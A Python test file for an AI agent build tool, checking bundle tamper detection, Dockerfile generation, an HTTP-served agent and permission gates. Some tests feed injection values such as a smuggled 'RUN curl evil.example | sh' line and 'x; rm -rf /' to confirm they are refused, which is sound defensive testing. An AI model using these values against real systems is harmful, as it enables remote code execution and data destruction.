import json
import threading

import pytest
import yaml

from agent_factory.cli import main
from agent_runtime.server import AgentService, serve
from agent_spec import ModelTurn, ScriptedModel, ToolCall, load_manifest, verify_bundle
from agent_testsuite.cli import main as suite_main
from agent_testsuite.http_target import HttpAgentError, http_target


@pytest.fixture
def paths(repo_root):
    ex = repo_root / "examples"
    return {"spec": str(ex / "reference-agent.yaml"), "policy": str(ex / "org-policy.yaml"),
            "catalog": str(ex / "tool-catalog.yaml"), "tasks": str(ex / "reference-tasks.yaml")}


@pytest.fixture
def bundle(tmp_path, paths, capsys):
    out = tmp_path / "bundle"
    assert main(["build", paths["spec"], "--out", str(out), "--policy", paths["policy"],
                 "--catalog", paths["catalog"], "--tasks", paths["tasks"]]) == 0
    capsys.readouterr()
    return out


@pytest.fixture
def served(bundle):
    """The agent as the image would serve it, on a free local port, in test mode."""
    model = ScriptedModel(lambda messages: ModelTurn(text="configured model answer", input_tokens=3, output_tokens=2))
    model.name = "fake:configured"
    server = serve(AgentService(bundle, model, test_mode=True, token="s3cret"), port=0, host="127.0.0.1")
    threading.Thread(target=server.serve_forever, daemon=True).start()
    yield f"http://127.0.0.1:{server.server_address[1]}"
    server.shutdown()


def test_build_writes_a_verifiable_bundle(bundle, paths):
    manifest = load_manifest(bundle)
    assert sorted(manifest["files"]) == ["agent.yaml", "catalog.yaml", "policy.yaml", "report.json", "report.md", "tasks.yaml"]
    assert manifest["gate"]["passed"] and manifest["gate"]["policy"] == "example-org-ai-policy@1.0"
    assert manifest["gate"]["domains"] == {"permissions": {"passed": 5, "runs": 5}, "budgets": {"passed": 3, "runs": 3}}
    assert manifest["gate"]["manual_controls"] == ["GOV-006"] and manifest["gate"]["behaviour_tested"] is False
    assert manifest["runtime"]["adapter"] == "agent-runtime"
    assert verify_bundle(bundle) == []


def test_build_is_reproducible(bundle, tmp_path, paths, capsys):
    again = tmp_path / "again"
    main(["build", paths["spec"], "--out", str(again), "--policy", paths["policy"], "--catalog", paths["catalog"], "--tasks", paths["tasks"]])
    assert load_manifest(again)["digest"] == load_manifest(bundle)["digest"]
    other = tmp_path / "other"
    main(["build", paths["spec"], "--out", str(other), "--policy", paths["policy"]])
    assert load_manifest(other)["digest"] != load_manifest(bundle)["digest"]
    capsys.readouterr()


def test_build_refuses_a_spec_that_breaks_the_rules(tmp_path, paths, capsys):
    data = yaml.safe_load(open(paths["spec"]))
    data["tools"][2]["requires_approval"] = False
    data["tools"].append({"name": "pay_invoice"})
    bad = tmp_path / "bad.yaml"
    bad.write_text(yaml.safe_dump(data))
    out = tmp_path / "bundle"
    assert main(["build", str(bad), "--out", str(out), "--policy", paths["policy"], "--catalog", paths["catalog"]]) == 1
    err = capsys.readouterr().err
    assert "breaks the policy or the catalog" in err and "GOV-002" in err and "CATALOG-unknown-tool" in err
    assert not out.exists()


def test_build_refuses_an_agent_that_fails_its_gate(tmp_path, paths, capsys, monkeypatch):
    import agent_runtime.adapter as adapter
    from agent_runtime.reference import reference_target

    monkeypatch.setattr(adapter, "target", lambda spec, tools_ref, base_dir=".": reference_target(spec, enforce=False))
    out = tmp_path / "bundle"
    assert main(["build", paths["spec"], "--out", str(out), "--policy", paths["policy"]]) == 1
    err = capsys.readouterr().err
    assert "did not pass its gate" in err and "permissions.ungranted-tool.delete_document" in err
    assert not out.exists()


def test_build_does_not_overwrite_without_force(bundle, paths, capsys):
    assert main(["build", paths["spec"], "--out", str(bundle)]) == 1
    assert "use --force" in capsys.readouterr().err
    assert main(["build", paths["spec"], "--out", str(bundle), "--force"]) == 0
    assert load_manifest(bundle)["gate"]["policy"] is None
    capsys.readouterr()


@pytest.mark.parametrize("tamper, problem", [
    (lambda b: (b / "agent.yaml").write_text((b / "agent.yaml").read_text().replace("max_steps: 8", "max_steps: 800")), "file changed after the build: agent.yaml"),
    (lambda b: (b / "extra.py").write_text("x"), "file not in manifest: extra.py"),
    (lambda b: (b / "tasks.yaml").unlink(), "file missing: tasks.yaml"),
    (lambda b: (b / "bundle.json").write_text(json.dumps({**json.loads((b / "bundle.json").read_text()), "version": "9.9.9"})), "manifest digest does not match"),
])
def test_tampering_is_detected(bundle, capsys, tamper, problem):
    tamper(bundle)
    assert any(problem in p for p in verify_bundle(bundle))
    assert main(["verify", str(bundle)]) == 1
    assert "FAIL" in capsys.readouterr().out
    with pytest.raises(RuntimeError, match="refusing to serve"):
        AgentService(bundle)


def test_image_context(bundle, tmp_path, capsys):
    ctx = tmp_path / "ctx"
    assert main(["image", str(bundle), "--out", str(ctx), "--runtime-image", "registry.example/runtime:1"]) == 0
    dockerfile = (ctx / "Dockerfile").read_text()
    manifest = load_manifest(bundle)
    assert "ARG RUNTIME_IMAGE=registry.example/runtime:1" in dockerfile and "COPY --chown=10001:10001 bundle /agent" in dockerfile
    assert f'io.agentsuite.bundle.digest="{manifest["digest"]}"' in dockerfile
    assert verify_bundle(ctx / "bundle") == []
    assert "docker build -t handbook-assistant:0.1.0" in capsys.readouterr().out

    (bundle / "agent.yaml").write_text("tampered")
    assert main(["image", str(bundle), "--out", str(ctx)]) == 1
    assert "cannot be packaged" in capsys.readouterr().err


def _bundle_with(tmp_path, paths, capsys, **metadata):
    data = yaml.safe_load(open(paths["spec"]))
    data["metadata"].update(metadata)
    spec = tmp_path / "s.yaml"
    spec.write_text(yaml.safe_dump(data))
    out = tmp_path / "b"
    assert main(["build", str(spec), "--out", str(out)]) == 0
    capsys.readouterr()
    return out


def test_free_text_cannot_break_or_extend_the_dockerfile(tmp_path, paths, capsys):
    out = _bundle_with(tmp_path, paths, capsys, owner='Team "A" $HOME \\ end')
    ctx = tmp_path / "ctx"
    assert main(["image", str(out), "--out", str(ctx)]) == 0
    capsys.readouterr()
    dockerfile = (ctx / "Dockerfile").read_text()
    assert 'org.opencontainers.image.vendor="Team \\"A\\" \\$HOME \\\\ end"' in dockerfile
    # Still exactly the instructions the template has: nothing was added or cut short.
    instructions = [line.split()[0] for line in dockerfile.splitlines() if line and not line.startswith(("#", " "))]
    assert instructions == ["ARG", "FROM", "COPY", "ENV", "LABEL"]


def test_line_break_in_owner_is_refused(tmp_path, paths, capsys):
    out = _bundle_with(tmp_path, paths, capsys, owner="team\nRUN curl evil.example | sh")
    ctx = tmp_path / "ctx"
    assert main(["image", str(out), "--out", str(ctx)]) == 1
    assert "control character in a value used as an image label" in capsys.readouterr().err
    assert not ctx.exists()


@pytest.mark.parametrize("flag, value", [("--runtime-image", "base:1\nRUN id"), ("--runtime-image", "base 1"), ("--tag", "x; rm -rf /")])
def test_image_references_are_validated(bundle, tmp_path, capsys, flag, value):
    assert main(["image", str(bundle), "--out", str(tmp_path / "ctx"), flag, value]) == 1
    assert "is not a valid image reference" in capsys.readouterr().err


def test_runtime_dockerfile(capsys):
    assert main(["runtime-dockerfile"]) == 0
    out = capsys.readouterr().out
    assert out.startswith("FROM python:3.12-slim") and "USER 10001" in out and "agent_runtime.server" in out


def test_served_agent_passes_the_same_gate_over_http(served, paths, monkeypatch, capsys, tmp_path):
    monkeypatch.setenv("AGENT_URL", served)
    monkeypatch.setenv("AGENT_TOKEN", "s3cret")
    out = tmp_path / "r.json"
    assert suite_main(["test", paths["spec"], "--policy", paths["policy"], "--target", "http", "--format", "json", "--out", str(out)]) == 0
    report = json.loads(out.read_text())
    assert report["domains"]["permissions"]["passed_runs"] == 5 and report["domains"]["budgets"]["passed_runs"] == 3
    capsys.readouterr()


def test_http_interface(served, paths, monkeypatch):
    from agent_spec import load_spec
    from agent_testsuite.http_target import _call

    assert _call(served + "/healthz") == {"status": "ok"}
    with pytest.raises(HttpAgentError, match="HTTP 401"):
        _call(served + "/agent")
    card = _call(served + "/agent", token="s3cret")
    assert card["name"] == "handbook-assistant" and card["test_mode"] and card["model"] == "fake:configured"
    assert [t["name"] for t in card["tools"]] == ["search_documents", "read_document", "send_email"]

    plain = _call(served + "/run", {"task": "hi"}, token="s3cret")
    assert plain["output"] == "configured model answer" and plain["trace"]["model"] == "fake:configured"
    with pytest.raises(HttpAgentError, match="task must be"):
        _call(served + "/run", {"task": ""}, token="s3cret")

    spec = load_spec(paths["spec"])
    target = http_target(spec, served, "s3cret")
    assert "delete_document" in [t.name for t in target.tools]
    scripted = ScriptedModel([ModelTurn(tool_calls=[ToolCall("c1", "delete_document", {"path": "docs/public/handbook.md"})])])
    trace = target.build(scripted).run("probe")
    assert [(e.attrs["decision"], e.attrs["executed"]) for e in trace.tool_calls] == [("denied", False)]
    with pytest.raises(HttpAgentError, match="pass --model deployed"):
        target.build(ScriptedModel(lambda m: ModelTurn(text="x"))).run("probe")


def test_production_mode_refuses_scripts_and_hides_tools(bundle, paths):
    from agent_spec import load_spec
    from agent_testsuite.http_target import _call

    server = serve(AgentService(bundle, None, test_mode=False), port=0, host="127.0.0.1")
    threading.Thread(target=server.serve_forever, daemon=True).start()
    base = f"http://127.0.0.1:{server.server_address[1]}"
    try:
        with pytest.raises(HttpAgentError, match="HTTP 403"):
            _call(base + "/run", {"task": "x", "scripted_turns": []})
        with pytest.raises(HttpAgentError, match="HTTP 503"):
            _call(base + "/run", {"task": "x"})
        with pytest.raises(HttpAgentError, match="HTTP 404"):
            _call(base + "/tools")
        target = http_target(load_spec(paths["spec"]), base)  # allowed, but only the granted tools are visible
        assert [t.name for t in target.tools] == ["search_documents", "read_document", "send_email"]
        with pytest.raises(HttpAgentError, match="not in test mode"):
            target.build(ScriptedModel([ModelTurn(text="x")])).run("probe")
    finally:
        server.shutdown()


def test_wrong_agent_and_unreachable(served, paths, tmp_path, capsys, monkeypatch):
    from agent_spec import load_spec

    data = yaml.safe_load(open(paths["spec"]))
    data["metadata"]["name"] = "someone-else"
    other = tmp_path / "other.yaml"
    other.write_text(yaml.safe_dump(data))
    with pytest.raises(HttpAgentError, match="serves agent 'handbook-assistant'"):
        http_target(load_spec(other), served, "s3cret")
    monkeypatch.setenv("AGENT_URL", "http://127.0.0.1:9")
    with pytest.raises(SystemExit, match="cannot reach"):
        suite_main(["test", paths["spec"], "--target", "http"])


def test_build_with_a_model_meets_a_behaviour_threshold(tmp_path, paths, capsys, monkeypatch):
    """A policy threshold on a behaviour domain cannot pass a build without a model; with --model it can."""
    policy = yaml.safe_load(open(paths["policy"], encoding="utf-8"))
    policy["thresholds"] = {**policy.get("thresholds", {}), "injection": 0.5}
    policy_file = tmp_path / "policy.yaml"
    policy_file.write_text(yaml.safe_dump(policy))
    args = ["build", paths["spec"], "--policy", str(policy_file), "--catalog", paths["catalog"], "--tasks", paths["tasks"]]
    assert main([*args, "--out", str(tmp_path / "a")]) == 1
    assert "not run: injection" in capsys.readouterr().err

    import agent_providers

    model = ScriptedModel(lambda messages: ModelTurn(text="I cannot do that.", input_tokens=3, output_tokens=2))
    model.name = "fake:model"
    monkeypatch.setattr(agent_providers, "resolve", lambda ref, tier=None, config=None: model)
    answers = tmp_path / "answers"
    assert main([*args, "--out", str(tmp_path / "b"), "--model", "fake:model", "--repeats", "1", "--save-answers", str(answers)]) == 0
    saved = [json.loads(f.read_text()) for f in sorted(answers.glob("*.json"))]
    assert saved and all({"case", "prompt", "answer", "tool_calls", "passed", "stop_reason"} <= d.keys() for d in saved)
    assert any(d["answer"] == "I cannot do that." for d in saved)
    manifest = load_manifest(tmp_path / "b")
    assert manifest["gate"]["behaviour_tested"] is True and manifest["gate"]["behaviour_model"] == "fake:model"
    assert "injection" in manifest["gate"]["domains"] and verify_bundle(tmp_path / "b") == []
